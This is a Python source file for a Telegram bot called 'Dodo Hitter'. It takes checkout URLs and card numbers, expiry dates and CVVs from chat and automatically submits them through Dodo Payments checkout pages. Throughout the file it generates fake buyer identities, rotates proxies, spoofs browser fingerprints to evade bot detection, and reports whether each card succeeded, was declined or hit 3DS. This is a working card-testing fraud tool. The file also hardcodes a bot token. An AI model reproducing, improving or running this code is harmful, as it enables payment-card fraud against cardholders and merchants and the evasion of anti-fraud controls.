#!/usr/bin/env python3
"""
Dodo Payments Telegram Hitter — Fully Compatible (All Checkout Types)
Supports:
  1. two_step   → Contact + Address → Continue to Payment → Card method + fields → Pay
  2. classic    → Everything on one page (contact + card visible together)
  3. elements   → Stripe-like iframe / Elements heavy card fields
"""

import asyncio
import base64
import json
import logging
import os
import random
import re
import time
from concurrent.futures import ThreadPoolExecutor
from typing import Optional, Dict, Any, Tuple, List

from playwright.async_api import async_playwright, Page, Browser, Locator
import telebot
from telebot import apihelper
from telebot.types import Message

# ────────────────────────────────────────────────
# CONFIG
# ────────────────────────────────────────────────
BOT_TOKEN = "9113937229:AAFPW_AzD6WTp_zFtv9CJ3Lo-7MLvBVIdMA"
PROXY_DB = "proxy_pool.json"

apihelper.SESSION_TIME_TO_LIVE = 5 * 60

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("dodo")

executor = ThreadPoolExecutor(max_workers=3)

# ────────────────────────────────────────────────
# PROXY MANAGER
# ────────────────────────────────────────────────
def load_proxies():
    if not os.path.exists(PROXY_DB): return []
    try:
        with open(PROXY_DB, "r") as f: return json.load(f)
    except Exception: return []

def save_proxies(proxies):
    with open(PROXY_DB, "w") as f: json.dump(proxies, f, indent=4)

def get_random_proxy():
    proxies = load_proxies()
    return random.choice(proxies) if proxies else None

def format_proxy_for_playwright(proxy_url):
    if not proxy_url: return None
    try:
        if "@" in proxy_url:
            scheme, rest = proxy_url.split("://")
            auth, server = rest.split("@")
            user, pwd = auth.split(":")
            return {"server": f"{scheme}://{server}", "username": user, "password": pwd}
        else: return {"server": proxy_url}
    except Exception: return None

async def test_proxy(proxy_url):
    proxy_dict = format_proxy_for_playwright(proxy_url)
    if not proxy_dict: return False, "Invalid format"
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox"])
            context = await browser.new_context(proxy=proxy_dict)
            page = await context.new_page()
            await page.goto("http://ip-api.com/json", timeout=10000)
            content = await page.inner_text("body")
            await browser.close()
            if "query" in content: return True, "Working"
            return False, "Blocked"
    except Exception as e: return False, str(e)[:50]

# ────────────────────────────────────────────────
# IDENTITY POOLS
# ────────────────────────────────────────────────
FIRST_NAMES = ["James","Olivia","Liam","Emma","Noah","Ava","Mateo","Sofia","Lucas","Isabella","Arjun","Priya","Omar","Fatima","Hiro","Yuki","Luca","Giulia","Pierre","Chloe","Wei","Mei","Raj","Ananya","Carlos","Elena","Ethan","Mia","Benjamin","Charlotte"]
LAST_NAMES = ["Smith","Johnson","Williams","Brown","Garcia","Martinez","Lee","Kim","Patel","Sharma","Ali","Hassan","Tanaka","Sato","Rossi","Ferrari","Dubois","Laurent","Müller","Schmidt","Singh","Chen","Rodriguez","Nguyen","Wilson","Anderson","Taylor","Thomas","Moore","Jackson"]
EMAIL_DOMAINS = ["gmail.com","outlook.com","proton.me","yahoo.com","icloud.com"]

COUNTRY_NAMES = {"US":"United States","GB":"United Kingdom","CA":"Canada","DE":"Germany","FR":"France","IN":"India","AU":"Australia"}
PHONE_PREFIX = {"US":"+1","CA":"+1","GB":"+44","DE":"+49","FR":"+33","IN":"+91","AU":"+61"}

COUNTRY_DATA = {
    "US": {"name":"United States","cities":["New York","Los Angeles","Chicago","Houston","Phoenix","Philadelphia","San Antonio","San Diego","Dallas","San Jose"],"states":["NY","CA","TX","FL","IL","PA","OH","GA","NC","MI","NJ","VA","WA","AZ","MA","TN","IN","MO","MD","WI"],"postal_fmt":"us_zip"},
    "GB": {"name":"United Kingdom","cities":["London","Manchester","Birmingham","Leeds","Liverpool","Glasgow","Edinburgh","Bristol","Sheffield","Newcastle"],"states":["Greater London","Greater Manchester","West Midlands","West Yorkshire","Merseyside","Tyne and Wear","South Yorkshire"],"postal_fmt":"uk_postcode"},
    "CA": {"name":"Canada","cities":["Toronto","Vancouver","Montreal","Calgary","Ottawa","Edmonton","Winnipeg","Quebec City","Hamilton","Halifax"],"states":["ON","QC","BC","AB","MB","SK","NS","NB","NL","PE"],"postal_fmt":"ca_postal"},
    "DE": {"name":"Germany","cities":["Berlin","Munich","Hamburg","Frankfurt","Cologne","Stuttgart","Düsseldorf","Dortmund","Essen","Leipzig"],"states":["Berlin","Bayern","Hamburg","Hessen","Nordrhein-Westfalen","Baden-Württemberg","Niedersachsen","Sachsen"],"postal_fmt":"de_plz"},
    "FR": {"name":"France","cities":["Paris","Lyon","Marseille","Toulouse","Nice","Nantes","Strasbourg","Montpellier","Bordeaux","Lille"],"states":["Île-de-France","Auvergne-Rhône-Alpes","Occitanie","Nouvelle-Aquitaine","Hauts-de-France","Grand Est"],"postal_fmt":"fr_code"},
    "IN": {"name":"India","cities":["Mumbai","Delhi","Bangalore","Hyderabad","Chennai","Kolkata","Pune","Ahmedabad","Jaipur","Lucknow"],"states":["Maharashtra","Delhi","Karnataka","Telangana","Tamil Nadu","West Bengal","Gujarat","Rajasthan","Uttar Pradesh"],"postal_fmt":"in_pin"},
    "AU": {"name":"Australia","cities":["Sydney","Melbourne","Brisbane","Perth","Adelaide","Gold Coast","Canberra","Newcastle","Wollongong","Hobart"],"states":["NSW","VIC","QLD","WA","SA","TAS","ACT","NT"],"postal_fmt":"au_postcode"},
}

# ────────────────────────────────────────────────
# GENERATORS
# ────────────────────────────────────────────────
def generate_postal(country: str) -> str:
    fmt = COUNTRY_DATA.get(country, {}).get("postal_fmt", "us_zip")
    if fmt == "us_zip": return f"{random.randint(10000, 99999)}"
    if fmt == "uk_postcode":
        L = "ABCDEFGHJKLMNPRSTUVWXYZ"; L2 = "ABDEFGHJLNPQRSTUWXYZ"
        return f"{random.choice(L)}{random.randint(1,9)}{random.choice(L)} {random.randint(1,9)}{random.choice(L2)}{random.choice(L2)}"
    if fmt == "ca_postal":
        L = "ABCEGHJKLMNPRSTVXY"; L2 = "ABCEGHJKLMNPRSTVWXYZ"
        return f"{random.choice(L)}{random.randint(0,9)}{random.choice(L2)} {random.randint(0,9)}{random.choice(L2)}{random.randint(0,9)}"
    if fmt == "de_plz": return f"{random.randint(10000, 99999)}"
    if fmt == "fr_code": return f"{random.randint(0, 99999):05d}"
    if fmt == "in_pin": return f"{random.randint(100000, 999999)}"
    if fmt == "au_postcode": return f"{random.randint(1000, 9999)}"
    return f"{random.randint(10000, 99999)}"

def generate_phone(country: str) -> str:
    prefix = PHONE_PREFIX.get(country, "+1")
    if country in ("US","CA"): return f"{prefix}{random.randint(2000000000, 9999999999)}"
    if country == "GB": return f"{prefix}{random.randint(7000000000, 7999999999)}"
    if country == "DE": return f"{prefix}{random.randint(1500000000, 1799999999)}"
    if country == "FR": return f"{prefix}{random.randint(600000000, 799999999)}"
    if country == "IN": return f"{prefix}{random.randint(6000000000, 9999999999)}"
    if country == "AU": return f"{prefix}{random.randint(400000000, 499999999)}"
    return f"{prefix}{random.randint(2000000000, 9999999999)}"

def generate_identity(country: str = "US") -> Dict[str, str]:
    first = random.choice(FIRST_NAMES); last  = random.choice(LAST_NAMES)
    digits = random.randint(10, 9999)
    email = f"{first.lower()}.{last.lower()}{digits}@{random.choice(EMAIL_DOMAINS)}"
    street = f"{random.randint(1,9999)} {random.choice(['Main','Oak','Maple','Cedar','Pine','Elm','Washington','Lake','Hill','Park','River','Sunset'])} {random.choice(['St','Ave','Rd','Blvd','Ln','Dr','Way','Ct'])}"
    data = COUNTRY_DATA.get(country, COUNTRY_DATA["US"])
    return {
        "first": first, "last": last, "full_name": f"{first} {last}",
        "email": email, "street": street,
        "city": random.choice(data["cities"]),
        "state": random.choice(data["states"]),
        "postal": generate_postal(country),
        "country": country,
        "phone": generate_phone(country)
    }

# ────────────────────────────────────────────────
# PARSER
# ────────────────────────────────────────────────
def parse_message(text: str) -> Tuple[Optional[Dict], Optional[str]]:
    text = text.strip()
    url_match = re.search(r'https?://[^\s<>"\']+', text)
    if not url_match: return None, "No checkout URL found"
    url = url_match.group(0).rstrip(".,;)")
    card_match = re.search(r'\b(\d[\d \-]{11,22}\d)\b', text)
    if not card_match: return None, "No card number found"
    card = re.sub(r'\D', '', card_match.group(1))
    if not (13 <= len(card) <= 19): return None, f"Card length invalid ({len(card)})"
    rest = text.replace(card_match.group(1), " ")
    month = year = None
    exp_match = re.search(r'\b(\d{1,2})\s*[/\-\s]\s*(\d{2,4})\b', rest)
    if exp_match:
        month = exp_match.group(1).zfill(2); y = exp_match.group(2)
        year = y if len(y) == 4 else "20" + y
    else:
        for t in re.findall(r'\b(\d{1,4})\b', rest):
            if month is None and 1 <= int(t) <= 12: month = t.zfill(2)
            elif year is None and ((len(t)==4 and 2020<=int(t)<=2040) or (len(t)==2 and 20<=int(t)<=40)): year = t if len(t)==4 else "20" + t
    cvv = None; consumed = {month, year, year[-2:] if year else None}
    for tok in re.findall(r'\b(\d{3,4})\b', rest):
        if tok not in consumed and tok != card[-4:]: cvv = tok; break
    email_match = re.search(r'[\w.\-]+@[\w.\-]+\.\w+', text)
    email = email_match.group(0) if email_match else None
    if not month or not year or not cvv: return None, f"Missing fields — month={month} year={year} cvv={cvv}"
    return {"url":url,"card":card,"month":month,"year":year,"cvv":cvv,"email":email}, None

# ────────────────────────────────────────────────
# PLAYWRIGHT HELPERS
# ────────────────────────────────────────────────
async def human_type(locator, text: str):
    try:
        await locator.click(timeout=3000)
        await locator.fill("")
        for ch in str(text):
            await locator.type(ch, delay=random.randint(25, 50))
    except Exception:
        try:
            await locator.fill(str(text))
        except Exception:
            pass

async def find_first_visible(page: Page, selectors: list, timeout: int = 1500) -> Optional[Locator]:
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=timeout):
                return loc
        except Exception:
            continue
    return None

async def find_first_visible_any_frame(page: Page, selectors: list, timeout: int = 1500) -> Tuple[Optional[Any], Optional[Locator]]:
    frames = [page.main_frame] + [f for f in page.frames if f != page.main_frame]
    for frame in frames:
        for sel in selectors:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=timeout):
                    return frame, loc
            except Exception:
                continue
    return None, None

async def fill_any_frame_human(page: Page, selectors: list, value: str, timeout: int = 4000) -> bool:
    loc = await find_first_visible(page, selectors, 1500)
    if loc:
        try:
            await human_type(loc, value)
            return True
        except Exception:
            pass
    frame, loc = await find_first_visible_any_frame(page, selectors, timeout)
    if not loc:
        return False
    try:
        tag = await loc.evaluate("el => el.tagName.toLowerCase()")
        if tag == "select":
            try:
                await loc.select_option(label=value)
            except Exception:
                await loc.select_option(value=value)
        else:
            await human_type(loc, value)
        return True
    except Exception:
        return False

async def set_country(page: Page, code: str) -> bool:
    country_sels = [
        'select[autocomplete="country"]',
        'select[name*="country" i]',
        'select[id*="country" i]',
        'button[aria-label*="country" i]',
        '[data-testid*="country" i]',
    ]
    loc = await find_first_visible(page, country_sels, 2000)
    if not loc:
        _, loc = await find_first_visible_any_frame(page, country_sels, 2000)
        if not loc:
            return False
    label = COUNTRY_NAMES.get(code, code)
    try:
        await loc.select_option(label=label)
        return True
    except Exception:
        pass
    try:
        await loc.select_option(value=code)
        return True
    except Exception:
        pass
    try:
        options = await loc.evaluate("el => Array.from(el.options).map(o => ({v: o.value, t: (o.textContent || '').trim()}))")
        for opt in options:
            if opt["t"].lower() == label.lower() or opt["t"].lower() == code.lower():
                await loc.select_option(value=opt["v"])
                return True
        for opt in options:
            if label.lower() in opt["t"].lower() or opt["t"].lower() in label.lower():
                await loc.select_option(value=opt["v"])
                return True
    except Exception:
        pass
    try:
        await loc.click()
        await asyncio.sleep(0.4)
        option = page.locator(f'text="{label}"').first
        if await option.is_visible(timeout=1500):
            await option.click()
            return True
    except Exception:
        pass
    return False

async def has_visible_error(page: Page) -> bool:
    error_sels = [
        '[role="alert"]', '[class*="error" i]', '[class*="decline" i]',
        '[class*="invalid" i]', '[class*="failed" i]',
        '[data-testid*="error" i]', '.Toastify__toast--error',
        '[class*="alert-danger" i]', '[class*="payment-error" i]'
    ]
    for frame in page.frames:
        for sel in error_sels:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=300):
                    txt = (await loc.inner_text()).lower()
                    if any(w in txt for w in ["declin", "fail", "invalid", "error", "insufficient", "not author", "do not honor", "card was"]):
                        return True
            except Exception:
                continue
    return False

# ────────────────────────────────────────────────
# OVERLAY / DROPDOWN KILLER
# ────────────────────────────────────────────────
async def close_overlays(page: Page):
    """Kill Google Places / Radix popper / any floating dropdown that blocks clicks."""
    try:
        for _ in range(3):
            await page.keyboard.press("Escape")
            await asyncio.sleep(0.15)
    except Exception:
        pass

    for sel in [
        'text="Total"',
        'text="Subtotal"',
        'text="Sales Tax"',
        '[class*="order-summary"]',
        'body',
    ]:
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=400):
                await loc.click(position={"x": 10, "y": 10}, force=True, timeout=1000)
                break
        except Exception:
            continue

    for sel in [
        'button:has-text("Enter manually")',
        'button:has-text("Enter address manually")',
        'text="Enter manually"',
        '[class*="manual" i]',
    ]:
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=600):
                await loc.click(force=True)
                await asyncio.sleep(0.3)
                break
        except Exception:
            continue

    await asyncio.sleep(0.3)

# ────────────────────────────────────────────────
# MODE DETECTION
# ────────────────────────────────────────────────
async def detect_mode(page: Page) -> str:
    card_sels = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[name*="cardnumber" i]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
        'input[name*="card" i][name*="number" i]',
    ]
    card_loc = await find_first_visible(page, card_sels, 1200)
    if not card_loc:
        _, card_loc = await find_first_visible_any_frame(page, card_sels, 1200)

    continue_sels = [
        'button:has-text("Continue to Payment")',
        'button:has-text("Continue")',
        'button#step1',
        'button[type="submit"]:has-text("Continue")',
    ]
    cont_loc = await find_first_visible(page, continue_sels, 1000)

    if card_loc and not cont_loc:
        for frame in page.frames:
            if frame != page.main_frame:
                try:
                    if await frame.locator('input[autocomplete="cc-number"], input[data-elements-stable-field-name="cardNumber"]').count() > 0:
                        return "elements"
                except Exception:
                    pass
        return "classic"

    if cont_loc:
        return "two_step"

    method_sels = [
        'button:has-text("Card")',
        '[role="button"]:has-text("Card")',
        'div:has-text("Card"):has(svg)',
        'text="Card information"',
    ]
    method_loc = await find_first_visible(page, method_sels, 800)
    if method_loc:
        return "two_step"

    return "classic"

# ────────────────────────────────────────────────
# FILL CONTACT + ADDRESS
# ────────────────────────────────────────────────
async def fill_contact_and_address(page: Page, identity: Dict[str, str]):
    log.info("Filling Contact + Address...")

    name_sels = [
        'input[autocomplete="name"]',
        'input[name*="name" i]:not([name*="card"])',
        'input[placeholder*="Full Name" i]',
        'input[placeholder*="Name" i]',
        'input[id*="name" i]:not([id*="card"])',
    ]
    await fill_any_frame_human(page, name_sels, identity["full_name"], timeout=3000)

    email_sels = [
        'input[type="email"]',
        'input[autocomplete="email"]',
        'input[name*="email" i]',
        'input[placeholder*="email" i]',
    ]
    await fill_any_frame_human(page, email_sels, identity["email"], timeout=3000)

    phone_sels = [
        'input[type="tel"]',
        'input[autocomplete="tel"]',
        'input[name*="phone" i]',
        'input[placeholder*="phone" i]',
    ]
    await fill_any_frame_human(page, phone_sels, identity.get("phone", ""), timeout=1500)

    await set_country(page, identity.get("country", "US"))
    await asyncio.sleep(0.4)

    street_sels = [
        'input[autocomplete="address-line1"]',
        'input[name*="address" i]:not([name*="email"]):not([name*="line2"])',
        'input[placeholder*="Address Line" i]',
        'input[placeholder*="Street" i]',
        'input[placeholder*="Address" i]',
        'input[id*="address" i]',
    ]
    await fill_any_frame_human(page, street_sels, identity["street"], timeout=3000)
    await asyncio.sleep(0.3)

    await close_overlays(page)

    city_sels = [
        'input[autocomplete="address-level2"]',
        'input[name*="city" i]',
        'input[placeholder*="City" i]',
        'input[id*="city" i]',
    ]
    await fill_any_frame_human(page, city_sels, identity["city"], timeout=2000)

    state_sels = [
        'input[autocomplete="address-level1"]',
        'select[name*="state" i]',
        'select[autocomplete="address-level1"]',
        'input[name*="state" i]',
        'input[placeholder*="State" i]',
        'input[id*="state" i]',
    ]
    await fill_any_frame_human(page, state_sels, identity["state"], timeout=2000)

    postal_sels = [
        'input[autocomplete="postal-code"]',
        'input[name*="zip" i]',
        'input[name*="postal" i]',
        'input[placeholder*="zip" i]',
        'input[placeholder*="postal" i]',
        'input[id*="zip" i]',
        'input[id*="postal" i]',
    ]
    await fill_any_frame_human(page, postal_sels, identity["postal"], timeout=2500)

    await close_overlays(page)
    await asyncio.sleep(0.4)

# ────────────────────────────────────────────────
# ENSURE CARD METHOD IS SELECTED
# ────────────────────────────────────────────────
async def ensure_card_method_selected(page: Page) -> bool:
    card_sels = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[name*="cardnumber" i]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
    ]
    loc = await find_first_visible(page, card_sels, 800)
    if loc:
        return True
    _, loc = await find_first_visible_any_frame(page, card_sels, 800)
    if loc:
        return True

    log.info("Card fields not visible yet → selecting Card payment method...")

    card_method_sels = [
        'button:has-text("Card")',
        '[role="button"]:has-text("Card")',
        'div[role="button"]:has-text("Card")',
        'button:has(svg):has-text("Card")',
        '[class*="payment-method"]:has-text("Card")',
        'div:has-text("Card"):near(:text("Cash App"))',
        'text="Card"',
    ]
    for sel in card_method_sels:
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=1200):
                await loc.click(force=True)
                log.info(f"Clicked Card method with: {sel}")
                await asyncio.sleep(1.8)
                return True
        except Exception:
            continue

    try:
        if await page.locator('text="Card information"').first.is_visible(timeout=800):
            return True
    except Exception:
        pass

    return False

# ────────────────────────────────────────────────
# FILL CARD FIELDS
# ────────────────────────────────────────────────
async def fill_card_fields(page: Page, card: str, month: str, year: str, cvv: str) -> bool:
    log.info("Filling Card fields...")

    await ensure_card_method_selected(page)
    await asyncio.sleep(1.0)

    card_sels = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[name*="cardnumber" i]',
        'input[name*="card" i][name*="number" i]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
        'input[placeholder*="1234" i]',
        'input[inputmode="numeric"][maxlength="19"]',
        'input[inputmode="numeric"][autocomplete="cc-number"]',
        '#cardNumber',
        'input[id*="cardNumber" i]',
        'input[id*="card-number" i]',
    ]

    card_ok = False
    for attempt in range(1, 9):
        if attempt in (3, 5, 7):
            await ensure_card_method_selected(page)
            await asyncio.sleep(0.8)

        card_ok = await fill_any_frame_human(page, card_sels, card, timeout=4500)
        if card_ok:
            log.info(f"Card number filled on attempt {attempt}")
            break
        log.info(f"Card field not ready, retry {attempt}/8...")
        await asyncio.sleep(1.6)

    if not card_ok:
        return False

    exp_sels = [
        'input[autocomplete="cc-exp"]',
        'input[data-elements-stable-field-name="cardExpiry"]',
        'input[placeholder*="MM" i]',
        'input[placeholder*="MM / YY" i]',
        'input[placeholder*="MM/YY" i]',
        'input[name*="expir" i]',
        'input[id*="expir" i]',
        'input[id*="cardExpiry" i]',
    ]
    exp_value = f"{month}/{year[-2:]}"
    exp_ok = await fill_any_frame_human(page, exp_sels, exp_value, timeout=3500)
    if not exp_ok:
        await fill_any_frame_human(page, ['select[name*="month" i]', 'input[name*="month" i]', 'select[id*="month" i]'], month, timeout=2000)
        await fill_any_frame_human(page, ['select[name*="year" i]', 'input[name*="year" i]', 'select[id*="year" i]'], year, timeout=2000)

    cvv_sels = [
        'input[autocomplete="cc-csc"]',
        'input[data-elements-stable-field-name="cardCvc"]',
        'input[placeholder*="CVC" i]',
        'input[placeholder*="CVV" i]',
        'input[name*="cvc" i]',
        'input[name*="cvv" i]',
        'input[id*="cvc" i]',
        'input[id*="cvv" i]',
        'input[id*="cardCvc" i]',
    ]
    await fill_any_frame_human(page, cvv_sels, cvv, timeout=3000)

    return True

# ────────────────────────────────────────────────
# MAIN HITTER
# ────────────────────────────────────────────────
async def hit_checkout(data: Dict[str, str]) -> Dict[str, Any]:
    url = data["url"]
    card = data["card"]
    month = data["month"]
    year = data["year"]
    cvv = data["cvv"]
    forced_email = data.get("email")

    result = {
        "status": "ERROR", "url": url, "snippet": "", "screenshot_b64": None,
        "mode": "unknown", "identity": {}, "country": "US", "error": None, "proxy": "None"
    }

    proxy_url = get_random_proxy()
    proxy_dict = format_proxy_for_playwright(proxy_url)
    if proxy_dict:
        result["proxy"] = proxy_url

    browser: Optional[Browser] = None
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(
                headless=True,
                args=[
                    "--disable-blink-features=AutomationControlled",
                    "--no-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-infobars",
                    "--window-size=1280,900",
                    "--disable-gpu",
                ]
            )
            context = await browser.new_context(
                viewport={"width": 1280, "height": 900},
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
                locale="en-US",
                timezone_id="America/New_York",
                proxy=proxy_dict
            )
            await context.add_init_script(
                "Object.defineProperty(navigator, 'webdriver', { get: () => undefined });"
                "Object.defineProperty(navigator, 'plugins', { get: () => [1,2,3,4,5] });"
                "Object.defineProperty(navigator, 'languages', { get: () => ['en-US','en'] });"
                "window.chrome = { runtime: {} };"
            )
            page = await context.new_page()

            log.info(f"Hitting {url} via proxy: {proxy_url if proxy_url else 'Direct'}")
            await page.goto(url, wait_until="domcontentloaded", timeout=60000)
            await asyncio.sleep(3.5)

            identity = generate_identity("US")
            if forced_email:
                identity["email"] = forced_email
            result["identity"] = identity
            log.info("Identity generated.")

            mode = await detect_mode(page)
            result["mode"] = mode
            log.info(f"Detected mode: {mode}")

            await fill_contact_and_address(page, identity)

            if mode == "two_step":
                log.info("Two-step flow → closing overlays + clicking Continue...")
                await close_overlays(page)
                await asyncio.sleep(0.5)

                continue_sels = [
                    'button:has-text("Continue to Payment")',
                    'button:has-text("Continue")',
                    'button#step1',
                    'button[type="submit"]:has-text("Continue")',
                    'button.inline-flex:has-text("Continue")',
                ]
                clicked = False
                for sel in continue_sels:
                    try:
                        loc = page.locator(sel).first
                        if await loc.is_visible(timeout=2000):
                            await loc.click(force=True, timeout=8000)
                            log.info(f"Continue clicked with selector: {sel}")
                            clicked = True
                            break
                    except Exception as e:
                        log.warning(f"Continue click attempt failed ({sel}): {e}")
                        continue

                if not clicked:
                    try:
                        loc = page.locator('button[type="submit"]').first
                        if await loc.is_visible(timeout=1500):
                            await loc.click(force=True)
                            clicked = True
                            log.info("Continue clicked via generic submit")
                    except Exception:
                        pass

                if clicked:
                    await asyncio.sleep(3.5)
                    try:
                        await page.wait_for_selector(
                            'text="Card", text="Pay now", input[autocomplete="cc-number"], button:has-text("Card")',
                            timeout=8000
                        )
                    except Exception:
                        pass
                    await asyncio.sleep(1.0)
                else:
                    log.warning("Could not find Continue button — proceeding anyway")

            card_filled = await fill_card_fields(page, card, month, year, cvv)
            if not card_filled:
                result["error"] = "Card field not found after all retries"
                result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode()
                return result

            log.info("Card details filled successfully")

            log.info("Submitting Payment...")
            submit_sels = [
                'button:has-text("Pay now")',
                'button:has-text("Pay Now")',
                'button:has-text("Pay")',
                'button:has-text("Complete")',
                'button:has-text("Submit")',
                'button[type="submit"]:visible',
                'button[id*="pay" i]',
                'button[class*="pay" i]',
            ]
            original_url = page.url
            submit_loc = await find_first_visible(page, submit_sels, 2500)
            if not submit_loc:
                _, submit_loc = await find_first_visible_any_frame(page, submit_sels, 2000)

            if submit_loc:
                try:
                    await submit_loc.click(force=True)
                except Exception:
                    await submit_loc.click()
            else:
                log.warning("No submit button found")

            await asyncio.sleep(6.0)

            current_url = page.url
            body_text = ""
            try:
                body_text = await page.inner_text("body")
            except Exception:
                pass
            body_lower = body_text.lower()

            if "3ds" in body_lower or "verify" in body_lower or "authentication" in body_lower or "challenge" in body_lower:
                result["status"] = "3DS"
                result["snippet"] = "3DS / authentication required"
            elif any(w in body_lower for w in ["thank you", "payment successful", "order confirmed", "success", "receipt"]):
                result["status"] = "SUCCESS"
                result["snippet"] = "Payment appears successful"
            elif await has_visible_error(page) or any(w in body_lower for w in ["declined", "do not honor", "insufficient", "invalid card", "failed"]):
                result["status"] = "DECLINED"
                result["snippet"] = "Card declined or error shown"
            else:
                if current_url != original_url and "checkout" not in current_url and "session" not in current_url:
                    result["status"] = "SUCCESS"
                    result["snippet"] = "Redirected after submit"
                else:
                    result["status"] = "UNKNOWN"
                    result["snippet"] = "No clear success/decline detected"

            try:
                result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode()
            except Exception:
                pass

            return result

    except Exception as e:
        log.exception("hit_checkout exception")
        result["error"] = str(e)[:200]
        return result
    finally:
        if browser:
            try:
                await browser.close()
            except Exception:
                pass

# ────────────────────────────────────────────────
# TELEGRAM BOT
# ────────────────────────────────────────────────
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

def format_result(res: Dict[str, Any]) -> str:
    status = res.get("status", "ERROR")
    mode = res.get("mode", "?")
    identity = res.get("identity", {})
    email = identity.get("email", "—")
    err = res.get("error") or res.get("snippet") or ""
    proxy = res.get("proxy", "None")

    lines = [
        f"<b>{status}</b> | <code>{mode}</code>",
        f"Email: <code>{email}</code>",
    ]
    if err:
        lines.append(f"Info: {err[:180]}")
    lines.append(f"Proxy: <code>{proxy[:40] if proxy else 'Direct'}</code>")
    return "\n".join(lines)

@bot.message_handler(commands=["start", "help"])
def cmd_start(message: Message):
    bot.reply_to(message, (
        "Dodo Hitter — Fully Compatible\n\n"
        "Send:\n"
        "<code>https://checkout.dodopayments.com/session/...</code>\n"
        "card month/year cvv\n\n"
        "Optional email on same line.\n"
        "Supports two_step / classic / elements layouts."
    ))

@bot.message_handler(commands=["proxy"])
def cmd_proxy(message: Message):
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        proxies = load_proxies()
        bot.reply_to(message, f"Proxies loaded: {len(proxies)}\nUse /proxy add <url> or /proxy clear")
        return
    action = parts[1].strip()
    if action.startswith("add "):
        url = action[4:].strip()
        proxies = load_proxies()
        if url not in proxies:
            proxies.append(url)
            save_proxies(proxies)
        bot.reply_to(message, f"Added. Total: {len(proxies)}")
    elif action == "clear":
        save_proxies([])
        bot.reply_to(message, "Proxy list cleared.")
    else:
        bot.reply_to(message, "Usage: /proxy add <proxy_url> | /proxy clear")

@bot.message_handler(func=lambda m: True)
def handle_message(message: Message):
    text = message.text or ""
    data, err = parse_message(text)
    if err:
        bot.reply_to(message, f"Parse error: {err}")
        return

    status_msg = bot.reply_to(message, f"Hitting ... {data['card'][-4:]}")

    def _run():
        return asyncio.run(hit_checkout(data))

    def _callback(fut):
        try:
            res = fut.result()
            text_out = format_result(res)
            try:
                bot.edit_message_text(text_out, message.chat.id, status_msg.message_id)
            except Exception as e:
                log.warning(f"edit_message_text failed: {e}")
                try:
                    bot.send_message(message.chat.id, text_out)
                except Exception:
                    pass
            if res.get("screenshot_b64") and res.get("status") in ("ERROR", "DECLINED", "UNKNOWN"):
                try:
                    import io
                    img = base64.b64decode(res["screenshot_b64"])
                    bot.send_photo(message.chat.id, io.BytesIO(img), caption=f"{res.get('status')} | {res.get('mode')}")
                except Exception:
                    pass
        except Exception as e:
            log.exception("callback error")
            try:
                bot.edit_message_text(f"ERROR: {str(e)[:150]}", message.chat.id, status_msg.message_id)
            except Exception:
                pass

    fut = executor.submit(_run)
    fut.add_done_callback(_callback)

if __name__ == "__main__":
    log.info("Dodo Hitter bot starting (Fully Compatible — all checkout types)...")
    bot.infinity_polling(timeout=60, long_polling_timeout=30)
